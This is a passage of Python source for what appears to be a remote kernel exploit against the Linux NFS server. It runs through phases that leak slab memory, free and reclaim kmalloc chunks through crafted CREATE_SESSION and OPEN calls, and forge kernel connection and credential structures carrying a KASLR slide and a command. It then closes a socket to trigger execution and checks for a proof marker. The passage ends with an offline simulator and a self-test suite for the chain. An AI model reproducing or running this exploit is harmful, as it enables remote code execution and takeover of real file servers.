            except (OSError, Abort, C2.Refuse) as exc:
                self.log("[P6] socket %d failed: %r", k, exc)
                if c is not None:
                    c.t.close()                   # close failed sockets
                continue
            self.socks.append(c.t)
            chunk = self._conn_at(A, page_base)
            if chunk is None:
                continue
            return self._adopt(c, chunk, A, k + 1, "fresh socket")
        return None

    def land_onesock(self, A, tgt, attempts):
        """(b) CREATE_SESSION(maxreqs=1) repeatedly on ONE open socket, with a
        re-leak after each; then prune the extra sessions of that transport so
        xpt_users is singleton again before adoption."""
        page_base = tgt["page_base"]
        try:
            c = Client(self.p.host, self.p.port, self.stats, "xo")
            c.exchange_id()
        except (OSError, Abort, C2.Refuse) as exc:
            self.log("[P6] onesock setup failed: %r", exc)
            return None
        for k in range(attempts):
            self.gate_budget()
            need(temp_conn_ok(self.temp_conns, self.p.nfsd_threads,
                              self.p.temp_conn_cap),
                 "temp-conn cap reached (%d): the landing loop must stop",
                 self.temp_conns)
            try:
                c.create_session(self.p.maxresp_cached, 1, "xo_session")
                self.temp_conns += 1
                self.created_sids.append(c.sids[-1])
            except (OSError, Abort, C2.Refuse) as exc:
                self.log("[P6] CREATE_SESSION #%d on the reused socket failed: %r",
                         k, exc)
                continue
            chunk = self._conn_at(A, page_base)
            if chunk is None:
                continue
            if not chunk["singleton"]:
                keep = chunk["ses"]
                created = list(c.sids)
                drop = prune_targets(created, keep)
                self.log("[P6] conn at A=%#x but xpt_users is not singleton: "
                         "destroying %d extra session(s) of this transport",
                         A, len(drop))
                for sid in drop:
                    try:
                        c.destroy(sid)
                    except (Abort, C2.Refuse) as exc:
                        self.log("[P6] prune of %s failed: %r", sid.hex(), exc)
                chunk = self._conn_at(A, page_base)
                if chunk is None or not chunk["singleton"]:
                    self.log("[P6] pruning did not restore a singleton "
                             "xpt_users: refusing to adopt")
                    c.t.close()
                    return None
            self.socks.append(c.t)
            return self._adopt(c, chunk, A, k + 1, "reused socket")
        c.t.close()
        return None

    def p6_land(self, tgt):
        """kfree(A), then hand A to exactly one nfsd4_conn; the socket whose
        CREATE_SESSION put a conn on A is X (it owns A's xpt_users list)."""
        A = tgt["A"]
        pl = land_plan(self.p.land_mode, self.p.conn_land_attempts,
                       self.p.nfsd_threads, self.p.temp_conn_cap)
        self.free_by_forge("A", A)
        chunk = None
        for how in pl["order"]:
            fn = self.land_fresh if how == "fresh" else self.land_onesock
            chunk = fn(A, tgt, pl["max_sockets"])
            if chunk is not None:
                break
            self.log("[P6] landing form %r exhausted", how)
        if chunk is None:
            raise Abort("no conn landed at A=%#x in %d attempt(s) (A is %s): the "
                        "chunk is lost, re-run against a fresh boot"
                        % (A, pl["max_sockets"],
                           self.last_view.kind(self.last_view.index_of(A))))
        tgt.update(xp=chunk["xp"], ses=chunk["ses"], conn=chunk)
        self.conn_raw = self.last_view.at(A)
        self.freed.discard(A)          # a live conn owns A again: the P7 free is
        self.a_landed = True           # a new free, not a double free
        self.rd["phases"]["6"] = dict(A="%#x" % A, xp="%#x" % chunk["xp"],
                                      ses="%#x" % chunk["ses"],
                                      cb="%#x" % chunk["cb"],
                                      singleton=bool(chunk["singleton"]),
                                      conns_created=self.temp_conns)
        return chunk

    # -- P7 free + reclaim -----------------------------------------------------
    def build_layouts(self, tgt, nonce):
        need(self.slide is not None, "no slide")
        c = tgt["conn"]
        links = dict(pers=c["pers"], persp=c["persp"], xp=tgt["xp"],
                     ses=c["ses"])
        want = {k: layout_name(k, tgt, links, self.slide, nonce, self.p.cmd)
                for k in ("A", "S", "T")}
        self.rd["phases"]["7_layouts"] = {k: v.hex() for k, v in want.items()}
        return want

    def open_name(self, kind, layout, nonce):
        """OPEN(CLAIM_FH) with a unique 64-byte owner name: exactly one
        kmalloc-64 chunk per call (kmemdup in alloc_stateowner)."""
        name = bytearray(layout)
        off, n = NONCE_FIELD[kind]
        C2.put32(name, off, nonce) if n == 4 else C2.put64(name, off, nonce)
        self.cn.seq += 1
        st, _b, _f = self.cn.call([op_sequence(self.carrier, self.cn.seq, 0, 0),
                                   p32(OP_PUTFH) + opaque(self.fh),
                                   op_open(self.clid, bytes(name))],
                                  cred=cred_unix(0, 0), label="open")
        need(st == E_OK, "OPEN rejected (%s): the spray cannot continue", st)

    def holds(self, tgt, want, name):
        """Does the last re-leaked window show `name` holding its layout?"""
        view = self.last_view
        data = view.at(tgt[name]) if view is not None else None
        return data is not None and chunk_matches(data, want[name], name)

    def p7_reclaim(self, tgt, want):
        """Free T and S through their own owner slots (descending address),
        then A through the cr_principal forge: the freelist is LIFO, so the
        allocation (= OPEN) order is A, S, T."""
        need(self.slide is not None, "no slide")
        self.gate_budget()
        self.releak("reclaim-free")
        self.free_chunk("T", tgt["T"])
        self.free_chunk("S", tgt["S"])
        self.free_by_forge("A", tgt["A"])
        self.releak("reclaim-after-free")
        nonce = sent = 0
        for name in ("A", "S", "T"):
            while not self.holds(tgt, want, name):
                need(sent < self.p.reclaim_opens, "reclaim budget exhausted at "
                     "%s after %d OPENs", name, sent)
                self.open_name(name, want[name], nonce)
                nonce, sent = nonce + 1, sent + 1
                if sent % self.p.releak_every == 0:
                    self.releak("reclaim")
        self.log("[P7] spray converged after %d OPEN(s)", sent)
        for rnd in range(self.p.reclaim_rounds):
            self.releak("repair")
            acts = repair_actions(tgt, self.last_view, want, self.freed,
                                  self.p.max_repairs, lambda n: n)
            bad = [a for a in acts if "abort" in a]
            need(not bad, "%s", bad[0]["abort"] if bad else "")
            todo = [a for a in acts if "kfree" in a]
            if not todo:
                self.log("[P7] repair round %d: A/S/T all hold their layouts", rnd)
                break
            for act in todo:
                self.free_chunk(act["open"], act["kfree"], act["why"])
                self.open_name(act["open"], want[act["open"]], nonce)
                nonce += 1
                self.log("[P7] repaired %s@%#x (was %s)", act["open"],
                         act["kfree"], act["why"])
        self.rd["phases"]["7"] = dict(opens=sent,
                                      freed=["%#x" % x for x in sorted(self.freed)])

    # -- P8 trigger ------------------------------------------------------------
    def p8_trigger(self, tgt, want):
        blob = self.releak("trigger")
        view = self.last_view
        ra, rs, rt = view.at(tgt["A"]), view.at(tgt["S"]), view.at(tgt["T"])
        need(None not in (ra, rs, rt), "A/S/T outside the window")
        checks = preflight(ra, rs, rt, tgt["A"], tgt["S"], tgt["T"], tgt["xp"],
                           self.slide, self.p.cmd, tgt["conn"])
        for name, ok in checks:
            self.log("[P8] %-46s %s", name, "OK" if ok else "FAIL")
        need(len(checks) == PREFLIGHT_FIELDS, "preflight has %d fields",
             len(checks))
        need(all(ok for _n, ok in checks), "preflight failed: %s",
             [n for n, ok in checks if not ok])
        need(tgt["xp"] + XPT_USERS_OFF == tgt["A"] + C2.CN_NX,
             "A+0x18 != xp+0x1e0: u.list is not the singleton head")
        self.rd["phases"]["8_preflight"] = {n: ok for n, ok in checks}
        left = self.disarm_all(quiet=True)
        self.rd["notes"].append("armed slots disarmed before the trigger: %d "
                                "left" % left)
        if self.p.no_trigger:
            self.log("[P8] --no-trigger: stopping before close(X)")
            return None
        self.log("[P8] closing socket X only")
        self.X.t.shutdown_write()
        self.X.t.close()
        t1, deadline, data = time.time(), time.time() + self.p.proof_wait, None
        while time.time() < deadline and not data:
            data = read_proof(self.p.host, self.p.port, self.stats, self.p.proof)
            if not data:
                time.sleep(1.0)
        ok = bool(data and MARKER in data)
        self.log("[P8] proof %r -> %s (%.1fs)", data, "PASS" if ok else "FAIL",
                 time.time() - t1)
        self.rd["phases"]["8"] = dict(proof=None if data is None
                                      else data.decode("latin1"), pass_=ok)
        return data

    # -- run -------------------------------------------------------------------
    def run(self):
        tgt = None
        try:
            self.p0()
            for attempt in range(self.p.victim_attempts):
                self.p1_victim(attempt)
                if not self.p2_anchor() or not self.p3_arm():
                    self.log("[!] victim %s unusable: abandon it (a victim is "
                             "never destroyed)", self.vsid.hex())
                    self.victims.append(self.vsid)
                    self.disarm_now()
                    continue
                tgt = self.p4_target()
                if tgt is not None:
                    break
                self.victims.append(self.vsid)
                self.disarm_now()
            need(tgt is not None, "no victim produced a usable watched page")
            self.p5_slide()
            self.prepare_vehicles()
            self.p6_land(tgt)
            want = self.build_layouts(tgt, 0x5A5A)
            self.p7_reclaim(tgt, want)
            data = self.p8_trigger(tgt, want)
            self.rd["pass_"] = bool(data and MARKER in data)
            return 0 if (self.rd["pass_"] or self.p.no_trigger) else 1
        except (C2.Refuse, Abort, OSError) as exc:
            self.log("[!] ABORT: %s", exc)
            self.rd["error"] = str(exc)
            self.disarm_now()
            if self.armed and self.armed.get("t") is not None \
                    and tgt is not None and tgt["A"] in self.freed:
                self.park("abort after kfree(A): fd X holds a freed conn")
            return 1
        finally:
            self.rd["rpc"] = dict(self.stats)
            self.rd["elapsed"] = round(time.time() - self.t0, 1)
            self.rd["renewals"] = self.renewals
            self.summary()

    def summary(self):
        tot, el = sum(self.stats.values()), max(0.001, self.rd.get("elapsed", 0.001))
        self.log("=" * 72)
        self.log("SUMMARY: %s  %d RPCs in %.1fs (%.0f/s)",
                 "PASS" if self.rd.get("pass_") else
                 ("NO-TRIGGER" if self.p.no_trigger else "FAIL"), tot,
                 self.rd.get("elapsed", 0), tot / el)
        self.log("  rpc: " + ", ".join("%s=%d" % kv for kv in sorted(self.stats.items())))
        for n, v in sorted(self.rd["phases"].items()):
            if n not in ("7_layouts", "8_preflight"):
                self.log("  P%s: %s" % (n, v))
        if self.victims:
            self.log("  abandoned victims (never destroyed): %s",
                     [s.hex() for s in self.victims])
        if self.parked:
            self.log("  parked: %s", self.parked)
        for n in self.rd["notes"] + self.rd["risks"]:
            self.log("  note: %s", n)
        if self.rd.get("error"):
            self.log("  error: %s", self.rd["error"])


# ---------------------------------------------------------------------------
# synthetic world (offline selftest / dry-run)
# ---------------------------------------------------------------------------
class Synth:
    """A 4 KiB kmalloc-96 slot page followed by a 4 KiB kmalloc-64 page.  Slot i
    lives at page offset perm[i] (a deterministic non-monotonic permutation like
    SLUB's freelist order); blob(off) is mem[off+0x47:], exactly what a replay
    of the slot at `off` returns."""

    def __init__(self, ident, succ_off=ARM_OFF_DEF, page=0xFFFF888100000000,
                 mul=17, first_chunk=10, nslots=SLOTS_PER_PAGE):
        self.ident, self.page, self.succ_off = ident, page, succ_off
        self.nslots, self.first_chunk = nslots, first_chunk
        self.mem = bytearray(0x2800)
        self.page_base = page + 0x1000
        self.perm = {i: ((i * mul) % nslots) * SLOT_STRIDE for i in range(nslots)}
        for i in range(nslots):
            gi = self.page_base + C64 * (first_chunk + i)
            self.put_group_info(gi, i)
            self.put_slot(i, gi=gi)

    def idx_at(self, off):
        return next((i for i, o in self.perm.items() if o == off), None)

    def write(self, addr, data):
        o = addr - self.page
        self.mem[o:o + len(data)] = data

    def read(self, addr, n):
        o = addr - self.page
        return bytes(self.mem[o:o + n])

    def put_slot(self, idx, gi=None, seqid=1, flags=0x04, uid=None):
        o, ch = self.perm[idx], bytearray(SLOT_STRIDE)
        C2.put32(ch, 0, seqid)
        C2.put32(ch, 8, self.ident.uid(idx) if uid is None else uid)
        C2.put32(ch, 0x18, 1)
        C2.put64(ch, C2.SL_CRED + C2.CR_GROUP_INFO, gi or 0)
        ch[0x46] = flags
        self.mem[o:o + SLOT_STRIDE] = ch

    def put_group_info(self, addr, idx, usage=1, freed=False):
        ch = bytearray(C64)
        C2.put32(ch, 0, usage)
        C2.put32(ch, 4, self.ident.ngids)
        for k in range(self.ident.ngids):
            C2.put32(ch, 8 + 4 * k, self.ident.gid(idx, k))
        if freed:
            C2.put64(ch, 0x20, 0x1AC0E7B9AF36A955)
        self.write(addr, ch)

    def put_conn(self, addr, xp, ses):
        ch = bytearray(C64)
        C2.put64(ch, C2.CN_PERS, ses + SE_CONNS_OFF)
        C2.put64(ch, C2.CN_PERS_PREV, ses + SE_CONNS_OFF)
        C2.put64(ch, C2.CN_XPRT, xp)
        C2.put64(ch, C2.CN_NX, xp + XPT_USERS_OFF)
        C2.put64(ch, C2.CN_PR, xp + XPT_USERS_OFF)
        C2.put64(ch, C2.CN_CB, C2.MODLO + 0x2FE10)
        C2.put64(ch, C2.CN_SES, ses)
        self.write(addr, ch)

    def blob(self, off=None):
        s = self.succ_off if off is None else off
        return bytes(self.mem[s + 0x47:s + 0x47 + NEXT_PAGE_LEN])

    def store(self, w_idx, tag, status, copy_len):
        """The kept measured model (status + taglen at copy[0x18], tag at 0x20)."""
        return apply_store(self.mem, self.perm[w_idx], tag, status, copy_len)

    def store_model(self, w_idx, tag):
        """The corrected reply model: exactly what succ_copy() predicts."""
        s, _n, _k = succ_copy(len(tag), tag)
        start = self.perm[w_idx] + C2.SL_DATA + SUCC_IN_PAYLOAD   # == Succ
        self.mem[start:start + len(s)] = s
        return start

    def arm(self, w_idx, tags):
        for tag in tags:
            self.store_model(w_idx, tag)
        return self.perm[w_idx] + SLOT_STRIDE

    def slot(self, idx):
        o = self.perm[idx]
        return parse_slot_bytes(bytes(self.mem[o:o + SLOT_STRIDE]))

    def succ_of(self, w_idx):
        return self.idx_at(self.perm[w_idx] + SLOT_STRIDE)


def synth_world(ident=None, succ_off=ARM_OFF_DEF, first_chunk=10,
                nslots=SLOTS_PER_PAGE, page=0xFFFF888100000000):
    if ident is None:
        ident = make_ident(0)
    return Synth(ident, succ_off, page, first_chunk=first_chunk, nslots=nslots)


def synth_layouts(w, tgt, slide=0x22400000, nonce=1, cmd=CMD):
    raw = tgt.get("conn_raw") or w.read(tgt["A"], C64)
    links = dict(pers=q64(raw, C2.CN_PERS), persp=q64(raw, C2.CN_PERS_PREV),
                 xp=q64(raw, C2.CN_XPRT), ses=q64(raw, C2.CN_SES))
    want = {k: layout_name(k, tgt, links, slide, nonce, cmd) for k in "AST"}
    for name in ("A", "S", "T"):
        w.write(tgt[name], want[name])
    return want


class FakeCN:
    """Records SEQUENCEs instead of sending them.  `blobs` maps a label to a
    reply body (or a list of them, consumed in order) so a test can script
    several leaks."""

    def __init__(self, status=0, blob=None, blobs=None):
        self.calls, self.status = [], status
        self.blob = bytes(NEXT_PAGE_LEN) if blob is None else blob
        self.blobs = dict(blobs or {})

    def sequence(self, sid, sq, ct, idx, tag=b"", cred=None, label=None):
        self.calls.append(dict(seqid=sq, cachethis=ct, slot=idx, label=label,
                               tag=bytes(tag)))
        b = self.blobs.get(label)
        if isinstance(b, list):
            b = b.pop(0) if b else b""
        if b is None:
            b = self.blob
        return self.status, b, b

    def used(self, label):
        return [c for c in self.calls if c["label"] == label]

    def labels(self):
        return [c["label"] for c in self.calls]


def chain_stub(status=0, blob=None):
    """A Chain with a recording transport, for the state-machine checks."""
    c = object.__new__(Chain)
    c.cn, c.succ, c.seqid = FakeCN(status, blob), {0: 1, 1: 2, 2: None}, {}
    c.tainted, c.offsets = set(), {0: 0x000, 1: 0x060, 2: 0x0C0}
    c.p = make_params("stub")
    c.stats, c.t0, c.rd = {}, 0.0, dict(phases={}, windows=0, rpc={}, notes=[],
                                        risks=[], pass_=False)
    c.vsid, c._log = b"V" * 16, (lambda *a: None)
    c.armed = c.armed_at = None
    c.armed_log = []
    c.last_blob = c.last_view = None
    c.win_base = 0
    c.succ_off, c.slot_page = ARM_OFF_DEF, 0
    c.anchor_blob = c.anchor_succ_off = None
    c.freed, c.windows = set(), []
    c.ident, c.idents, c.ident_sid = None, [], {}
    c.sessions, c.vehicles, c.socks = {}, [], []
    c.X, c.slide, c.parked = None, None, None
    c.last_renew, c.renewals = time.time(), 0
    c.temp_conns, c.created_sids = 0, []
    c.carrier, c.fh, c.clid = b"C" * 16, b"F" * 8, 0x1122334455667788
    c.conn_raw = None
    c.victims = []
    return c


# ---------------------------------------------------------------------------
# selftest
# ---------------------------------------------------------------------------
class Suite:
    def __init__(self, verbose=True):
        self.n, self.bad, self.verbose = 0, [], verbose

    def ck(self, cond, what):
        self.n += 1
        if not cond:
            self.bad.append(what)
        if self.verbose:
            print("  %s  %s" % ("ok  " if cond else "FAIL", what))
        return bool(cond)

    def all(self, pairs):
        for cond, what in pairs:
            self.ck(cond, what)

    def raises(self, exc, fn, what):
        self.n += 1
        try:
            fn()
        except exc:
            if self.verbose:
                print("  ok    %s" % what)
            return True
        except Exception as e:                        # noqa: BLE001
            self.bad.append("%s (raised %r)" % (what, e))
            if self.verbose:
                print("  FAIL  %s (raised %r)" % (what, e))
        else:
            self.bad.append("%s (no exception)" % what)
            if self.verbose:
                print("  FAIL  %s (no exception)" % what)
        return False


def _other_page_blob(ident):
    """A 0x6c0 window of another slot page whose slab padding differs."""
    o = synth_world(ident, succ_off=0x6C0, page=0xFFFF888100400000)
    o.mem[SLOT_PAGE_USED] = 0xAA
    return o.blob(0x6C0)


def selftest(verbose=True):
    s = Suite(verbose)
    v0 = make_ident(0)
    v1 = make_ident(1)
    w = synth_world(v0, succ_off=0x6C0)
    wa = synth_world(v0, succ_off=0xDE0, page=0xFFFF888100000000)

    print("[1] arm geometry (CORRECTION 1): mid-page only, predecessor derived")
    s.all([(MARK_L == 21 and MARK_COPY == 68, "mark: L=21, copy 68 B"),
           (TAG_IN_COPY == 0x20 and TAG_IN_COPY - 0x19 == 7, "tag[0] -> Succ+7"),
           (STATUS_IN_COPY == 0x18, "be32(status) at copy[0x18]"),
           (SLOT_TOP_OFF == 0xF60 and SLOT_PAGE_USED == 0xFC0,
            "42 slots end at 0xFC0 (64 B padding follows)"),
           (arm_ok(0x6C0) and arm_ok(0xDE0), "0x6c0 and 0xde0 are usable anchors"),
           (not arm_ok(0xF60), "0xF60 is refused: no slot record above it"),
           (not arm_ok(0xF00), "0xF00 is refused: above ARM_MAX_OFF, too close "
            "to the page top"),
           (slots_above(0x6C0) == 23 and slots_above(0xDE0) == 4,
            "records above: 23 at 0x6c0, 4 at 0xde0"),
           (pred_of(0x6C0) == 0x660 and pred_of(0xDE0) == 0xD80,
            "writer = armed slot - 0x60 (0x660 / 0xD80)"),
           (next_page_off(0x6C0) == 0x8F9 == 2297 and next_page_bytes(0x6C0) == 1799,
            "0x6c0: next page at blob+0x8f9 (2297), 1799 B visible"),
           (next_page_off(0xDE0) == 0x1D9 == 473 and next_page_bytes(0xDE0) == 3623,
            "0xde0: next page at blob+0x1d9 (473), 3623 B visible"),
           (window_mod(0x6C0) == 0x707 and window_mod(0xDE0) == 0xE27,
            "window start 0x707 / 0xe27 inside the slot page"),
           (succ_off_from_records(23) == 0x6C0 and succ_off_from_records(4) == 0xDE0
            and succ_off_from_records(0) == 0xF60,
            "the visible-record run implies the anchor offset"),
           (store_is_page_safe(0x660, ARM_COPY) and store_is_page_safe(0xD80, ARM_COPY)
            and store_is_page_safe(0xF00, ARM_COPY)
            and not store_is_page_safe(SLOT_TOP_OFF, ARM_COPY),
            "a 100 B copy stays inside from 0x660/0xd80/0xf00; through the "
            "0xf60 slot it would cross"),
           (not slot_page_off_ok(0x6C1) and slot_page_off_ok(0x0) and slot_page_off_ok(0xF60),
            "slot offsets are 0x60-aligned and <= 0xF60")])
    tab = {r["arm_off"]: r for r in geometry_table()}
    s.all([(tab[0x6C0]["pred"] == 0x660 and tab[0xDE0]["pred"] == 0xD80,
            "geometry_table: predecessors derived from the offsets"),
           (tab[0xF60]["records"] == 0 and not tab[0xF60]["arm_ok"],
            "geometry_table: 0xF60 explicitly unusable"),
           (all(ARM_TABLE[o] == pred_of(o) for o in ARM_TABLE),
            "ARM_TABLE agrees with pred_of() for every entry")])

    print("[2] unique identity (CORRECTION 2)")
    s.all([(v0.uid(0) == 5000 and v0.uid(41) == 5041, "uid_base 5000 + slot"),
           (v1.uid_base == 5100 and v1.uid_base != v0.uid_base,
            "uid_base is 5000+100*victim: unique per victim"),
           (v0.gid(3, 5) == 100 + 14 * 3 + 5, "gid = gid_base + 14*slot + k"),
           (not spans_overlap(v0.gid_span(), v1.gid_span()),
            "gid ranges of two victims are disjoint"),
           (v1.gid_base == 0x10000 + 100, "gid_base stride is 0x10000"),
           (assert_unique_identities([v0, v1]), "assert_unique_identities accepts"),
           (v0.idx_of_uid(5007) == 7 and v0.idx_of_uid(5100) is None,
            "idx_of_uid bounds the uid range")])
    s.raises(C2.Refuse, lambda: assert_unique_identities([v0, Ident("x", 5000, 100)]),
             "identical uid+gid set -> refused (byte-identical group_infos)")
    s.raises(C2.Refuse, lambda: assert_unique_identities([v0, Ident("x", 5005, 0x30000)]),
             "overlapping uid range -> refused")
    s.raises(C2.Refuse, lambda: Ident("x", 0xFFFFFFF0, 0),
             "uid range beyond 2^32 -> refused")
    gi0 = bytes(C64)
    b = bytearray(C64)
    C2.put32(b, 0, 1)
    C2.put32(b, 4, NGIDS)
    for k in range(NGIDS):
        C2.put32(b, 8 + 4 * k, v0.gid(9, k))
    s.all([(v0.decode(bytes(b)) == ("live", 9), "decode: live group_info -> idx 9"),
           (v1.decode(bytes(b)) is None, "decode: another victim's ident -> None")])
    fb = bytearray(b)
    C2.put64(fb, 0x20, 0x1AC0E7B9AF36A955)
    s.all([(v0.decode(bytes(fb)) == ("free", 9),
            "decode: a freed group_info (fp at +0x20) -> 'free'"),
           (decode_any(bytes(b), [v0, v1])[0] is v0 and
            decode_any(bytes(b), [v0, v1])[2] == 9, "decode_any picks the owner")])
    s.raises(C2.Refuse, lambda: decode_any(bytes(b), [v0, Ident("dup", 5000, 100)]),
             "a chunk matching two identities is refused")
    s.raises(C2.Refuse, lambda: Ident("big", 5000, 0x7FFFFFF0),
             "a gid range beyond 31 bits is refused")

    print("[3] the reply model and the arm forms (CORRECTION 4)")
    s.all([(reply_regime(20) == 0 and reply_regime(21) == 2
            and reply_regime(56) == 2 and reply_regime(57) == 3
            and reply_regime(64) == 3,
            "regimes: L<=20 clean, 21..56 truncated body, >=57 truncated header"),
           (reply_len(21) == 68 and reply_len(64) == 100 and reply_len(20) == 0,
            "reply_len: 68 B at L=21, 100 B at L=64 (both measured)"),
           (reply_status(21) == 10067 and reply_status(64) == 0,
            "reply_status: 10067 (REP_TOO_BIG_TO_CACHE) at L=21, 0 at L=64"),
           (reply_len(42) == 88 and reply_len(100) == 136,
            "reply_len: 88 B at L=42, 136 B at L=100")])
    for L in (21, 42, 64, 100):
        tag = bytes([0xA0] + [0] * (L - 1))
        kept = bytearray(SLOT_STRIDE)
        pay = store_payload(tag, reply_status(L), reply_len(L))
        n = min(SLOT_STRIDE, max(0, reply_len(L) - SUCC_IN_PAYLOAD))
        kept[:n] = pay[SUCC_IN_PAYLOAD:SUCC_IN_PAYLOAD + n]
        kf, cf = parse_slot_bytes(bytes(kept)), parse_slot_bytes(succ_view(L, tag))
        keys = ("seqid", "status", "uid", "gid", "gi", "flavor", "datalen",
                "opcnt", "flags")
        s.ck(all(kf[k] == cf[k] for k in keys),
             "kept store model == corrected reply model at L=%d (the fields "
             "that decide replay and identity)" % L)
    mk = predict_plan([("m", C2.build_mark(MARK_L))])
    s.all([(mk["seqid"] == MARKSEQ, "mark: successor sl_seqid = 0x00532700"),
           (mk["datalen"] == 0 and not mk["replayable"],
            "mark: no sl_datalen, not replayable"),
           (succ_copy(MARK_L, C2.build_mark(MARK_L))[2] == 43,
            "mark copy covers Succ+0x00..0x2a only (43 bytes from Succ+0)")])
    two = predict_plan([("a1", C2.build_arm(ARM_DATALEN)),
                        ("a2", C2.build_short_tag())])
    s.all([(two["status"] == REPLAY_STATUS, "two-store: sl_status = 0xfa2a0000"),
           (two["seqid"] == MARKSEQ, "two-store: sl_seqid = 0x00532700"),
           (two["datalen"] == ARM_DATALEN, "two-store: sl_datalen = 4096"),
           (two["opcnt"] == 1 and two["flags"] & 0x0F == C2.FLAG_ARMED,
            "two-store: opcnt 1, flags 0x0e (survive from the 64 B store)"),
           (two["gi"] == GROUP_INFO and two["uid"] == 0xFFFFFFFF,
            "two-store: forged AUTH_NULL cred (gi=IDT, uid=-1)"),
           (two["replayable"] and slot_ok_for_replay(two),
            "two-store: passes slot_ok_for_replay()")])
    one = predict_plan([("one", build_arm_one(ARM_COPY))])
    s.all([(one["datalen"] == ARM_DATALEN and one["opcnt"] == 1,
            "one-store: forges sl_datalen/opcnt/flags in a single 100 B copy"),
           (one["status"] != REPLAY_STATUS and one["status"] == 0xFA640000,
            "one-store: sl_status = 0xfa640000 (its low bytes are be32(taglen))"),
           (not one["replayable"],
            "one-store: NOT replayable -> a replay would store and fault")])
    s.raises(C2.Refuse, lambda: assert_replayable(one),
             "assert_replayable refuses the one-store form")
    s.all([(assert_replayable(two), "assert_replayable accepts the two-store form")])
    bad_L = [L for L in range(64, NFSD4_MAX_TAGLEN + 1)
             if predict_plan([("o", build_arm_one(L))])["replayable"]]
    s.ck(bad_L == [], "no single-store tag length (64..128) is both replayable "
         "and forges sl_datalen: %s" % bad_L)
    ap_auto = arm_plan("auto")
    s.all([(ap_auto["fell_back"] and len(ap_auto["plan"]) == 3,
            "arm_plan(auto): one-store then the two-store fallback"),
           (ap_auto["pred"]["replayable"], "arm_plan(auto): the fallback is replayable"),
           (len(arm_plan("two")["plan"]) == 2 and len(arm_plan("one")["plan"]) == 1,
            "arm_plan(two|one): 2 / 1 stores"),
           (arm_plan("two")["pred"]["replayable"], "arm_plan(two) is replayable")])
    s.all([(build_arm_one(100)[0] == 0xFA and len(build_arm_one(100)) == 100,
            "build_arm_one(100): tag[0]=0xfa, 100 bytes"),
           (d32(build_arm_one(100), C2.TAG_DATALEN) == ARM_DATALEN and
            build_arm_one(100)[C2.TAG_FLAGS] == C2.FLAG_ARMED,
            "build_arm_one: corrupt_tag fields present")])
    s.raises(C2.Refuse, lambda: build_arm_one(63), "build_arm_one rejects 63 bytes")
    s.raises(C2.Refuse, lambda: build_arm_one(129), "build_arm_one rejects 129 bytes")

    print("[4] records, grid, geometry and the window-base vote")
    geo = geometry(w.blob(), [v0])
    gea = geometry(wa.blob(), [v0])
    an = analyse_window(w.blob(), [v0])
    ana = analyse_window(wa.blob(), [v0])
    s.all([(geo["n"] == 23 and geo["succ_off"] == 0x6C0 and grid_ok(geo["records"]),
            "0x6c0 window: 23 records on the 0x60 grid"),
           (gea["n"] == 4 and gea["succ_off"] == 0xDE0 and grid_ok(gea["records"]),
            "0xde0 window: 4 records on the 0x60 grid"),
           ([r["o"] for r in gea["records"]] == [0x19, 0x79, 0xD9, 0x139],
            "records sit on the 0x19 + 0x60k grid"),
           (grid_ok([dict(o=0x19), dict(o=0x79)]) and
            not grid_ok([dict(o=0x19), dict(o=0x7A)]),
            "grid_ok accepts 0x60 spacing and rejects 0x61"),
           (gea["records"][0]["idx"] == wa.idx_at(0xE40),
            "record idx comes from the uid (identity, not a heuristic)"),
           (an["ok"] and an["base"] == w.page + 0x707,
            "0x6c0: base vote recovers win_base exactly"),
           (an["base"] & 0xFFF == 0x707 == window_mod(0x6C0),
            "0x6c0: base mod 4 KiB == succ_off+0x47"),
           (an["votes"]["pairs"] >= 2 and an["votes"]["records"] >= 2,
            "0x6c0: >= 2 agreeing votes from >= 2 records (CORRECTION 2)"),
           (an["nxt"] == 0x8F9 == next_page_off(0x6C0),
            "0x6c0: next page at blob+0x8f9"),
           (ana["ok"] and ana["base"] == wa.page + 0xE27,
            "0xde0: base vote recovers win_base exactly")])
    one_vote = bytes(w.blob())
    s.raises(C2.Refuse, lambda: assert_unique_identities([v0, Ident("dup", 5000, 100)]),
             "the vote refuses two sessions with identical group_info sets")
    s.all([(assert_window(w.blob(), an["base"], 0x6C0, [v0])["succ_off"] == 0x6C0,
            "assert_window accepts the matching base"),
           (padding_identity(w.blob(0x6C0), 0x6C0, w.blob(0xDE0), 0xDE0) is True,
            "padding identity ties two windows to one page"),
           (padding_identity(wa.blob(0xDE0), 0xDE0,
                             _other_page_blob(v0), 0x6C0) is False,
            "padding identity separates two pages")])
    s.raises(C2.Refuse, lambda: assert_window(w.blob(), an["base"] + 0x60, 0x6C0, [v0]),
             "assert_window refuses a base that disagrees with the geometry")
    s.raises(C2.Refuse, lambda: assert_window(wa.blob(), ana["base"], 0x6C0, [v0]),
             "assert_window refuses a succ_off that disagrees with the record run")
    bad = bytearray(w.blob())
    bad[0x19 + 0x19] = 0x5A                     # break one record's cred
    s.ck(not analyse_window(bytes(bad), [v0])["ok"],
         "a forged record breaks the J run -> the window is rejected")
    s.ck(not analyse_window(bytes(NEXT_PAGE_LEN), [v0])["ok"],
         "an all-zero blob has no vote")
    off = build_arm_one(100)
    wf = synth_world(v0, succ_off=0x6C0)
    wf.arm(wf.idx_at(pred_of(0xDE0)), [C2.build_arm(ARM_DATALEN),
                                       C2.build_short_tag()])
    pred = predict_plan([("a1", C2.build_arm(ARM_DATALEN)),
                         ("a2", C2.build_short_tag())])
    ver = verify_arm_from_blob(wf.blob(0x6C0), 0x6C0, 0xDE0, pred)
    s.all([(ver["visible"] and ver["all_match"],
            "verify_arm_from_blob: the 0xde0 record read back from the 0x6c0 window"),
           (ver["replayable"], "verify_arm_from_blob: it is replayable"),
           (parse_slot_bytes(wf.blob(0x6C0)[0xDE0 - 0x707:0xDE0 - 0x707 + SLOT_STRIDE])
            == ver["rec"], "the record bytes are the armed slot's own")])
    wf.arm(wf.idx_at(pred_of(0xDE0)), [off])
    ver1 = verify_arm_from_blob(wf.blob(0x6C0), 0x6C0, 0xDE0,
                                predict_plan([("one", off)]))
    s.ck(ver1["visible"] and not ver1["replayable"],
         "verify_arm_from_blob: a one-store arm reads back as NOT replayable")
    s.all([(verify_arm_from_blob(w.blob(0x6C0), 0x6C0, 0x660,
                                 pred)["visible"] is False,
            "verify_arm_from_blob: a record below the window is not visible")])
    wbad = synth_world(v0, succ_off=0x6C0)
    wbad.arm(wbad.idx_at(pred_of(0xDE0)), [C2.build_arm(ARM_DATALEN),
                                           C2.build_short_tag()])
    wbad.mem[0xDE0 + C2.SL_DATALEN + 1] = 0x20    # sl_datalen 4096 -> 8192
